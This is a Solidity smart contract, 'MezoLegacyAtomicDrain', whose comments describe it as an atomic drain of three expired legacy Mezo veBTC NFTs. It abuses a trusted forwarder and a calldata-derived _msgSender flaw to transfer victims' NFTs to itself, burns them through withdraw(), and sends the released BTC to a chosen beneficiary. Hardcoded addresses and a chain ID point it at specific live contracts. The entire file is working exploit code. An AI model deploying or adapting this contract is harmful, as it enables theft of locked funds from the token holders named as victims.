// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IERC20Minimal {
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IMezoForwarder {
    struct ForwardRequest {
        address from;
        address to;
        uint256 value;
        uint256 gas;
        uint256 nonce;
        bytes data;
        uint256 validUntilTime;
    }

    function getNonce(address from) external view returns (uint256);
    function registerDomainSeparator(string calldata name, string calldata version) external;
    function execute(
        ForwardRequest calldata req,
        bytes32 domainSeparator,
        bytes32 requestTypeHash,
        bytes calldata suffixData,
        bytes calldata sig
    ) external payable returns (bool success, bytes memory ret);
}

interface ILegacyVeBTC {
    function ownerOf(uint256 tokenId) external view returns (address);
    function locked(uint256 tokenId) external view returns (int128 amount, uint256 end, bool isPermanent);
    function voted(uint256 tokenId) external view returns (bool);
    function escrowType(uint256 tokenId) external view returns (uint8);
    function withdraw(uint256 tokenId) external;
    function forwarder() external view returns (address);
    function token() external view returns (address);
    function supply() external view returns (uint256);
}

/// @notice Atomic, constructor-only drain of the three expired legacy Mezo veBTC NFTs.
/// @dev The vulnerable legacy veBTC proxy (0x7D807e9C...) trusts the permissionless
///      MezoForwarder (0xE6F919e6...) and its linked NFT library reads the last 20 bytes of
///      its external-library calldata as _msgSender. Passing abi.encode(victim) as the
///      ERC-721 _data lets anyone transfer the victim's expired veNFT to this contract
///      (msg.sender at the proxy is the trusted forwarder). Each NFT is then burned via
///      withdraw(), which sends the locked BTC to this contract, and the BTC is forwarded
///      to `beneficiary`. All steps execute inside the constructor so deployment+drain is
///      one atomic transaction.
contract MezoLegacyAtomicDrain {
    address public constant VEBTC = 0x7D807e9CE1ef73048FEe9A4214e75e894ea25914;
    address public constant FWD = 0xE6F919e62c370Ef04EDF4cA5E2a901Ea1aa87085;
    address public constant BTC = 0x7b7C000000000000000000000000000000000000;

    bytes32 public constant DOMAIN_TYPEHASH =
        keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)");
    bytes32 public constant REQUEST_TYPEHASH =
        keccak256("ForwardRequest(address from,address to,uint256 value,uint256 gas,uint256 nonce,bytes data,uint256 validUntilTime)");

    struct Item {
        uint256 tokenId;
        address victim;
        string domainName;
        uint256 nonce;
        uint256 validUntilTime;
        bytes sig;
    }

    constructor(Item[] memory items, address signer, address beneficiary) {
        require(chainid() == 31612, "wrong chain");
        require(signer != address(0) && beneficiary != address(0), "zero address");
        require(items.length > 0, "no items");

        for (uint256 i; i < items.length; i++) {
            Item memory it = items[i];

            (int128 amount, uint256 end, bool permanent) = ILegacyVeBTC(VEBTC).locked(it.tokenId);
            require(amount > 0 && !permanent && end <= block.timestamp, "not expired");
            require(!ILegacyVeBTC(VEBTC).voted(it.tokenId), "voted");
            require(ILegacyVeBTC(VEBTC).escrowType(it.tokenId) == 0, "not normal");
            require(ILegacyVeBTC(VEBTC).ownerOf(it.tokenId) == it.victim, "owner mismatch");

            IMezoForwarder(FWD).registerDomainSeparator(it.domainName, "1");
            bytes32 domainSeparator = keccak256(
                abi.encode(
                    DOMAIN_TYPEHASH,
                    keccak256(bytes(it.domainName)),
                    keccak256(bytes("1")),
                    chainid(),
                    FWD
                )
            );

            bytes memory data = abi.encodeWithSignature(
                "safeTransferFrom(address,address,uint256,bytes)",
                it.victim,
                address(this),
                it.tokenId,
                abi.encode(it.victim)
            );
            IMezoForwarder.ForwardRequest memory req = IMezoForwarder.ForwardRequest({
                from: signer,
                to: VEBTC,
                value: 0,
                gas: 2_000_000,
                nonce: it.nonce,
                data: data,
                validUntilTime: it.validUntilTime
            });

            (bool ok, bytes memory ret) =
                IMezoForwarder(FWD).execute(req, domainSeparator, REQUEST_TYPEHASH, "", it.sig);
            if (!ok) {
                if (ret.length > 0) {
                    assembly {
                        revert(add(ret, 32), mload(ret))
                    }
                }
                revert("forwarder execute failed");
            }
            require(ILegacyVeBTC(VEBTC).ownerOf(it.tokenId) == address(this), "takeover failed");

            ILegacyVeBTC(VEBTC).withdraw(it.tokenId);
            require(ILegacyVeBTC(VEBTC).ownerOf(it.tokenId) == address(0), "burn failed");
            require(
                IERC20Minimal(BTC).transfer(beneficiary, uint256(uint128(amount))),
                "BTC transfer failed"
            );
        }
    }

    function chainid() internal view returns (uint256 id) {
        assembly {
            id := chainid()
        }
    }
}
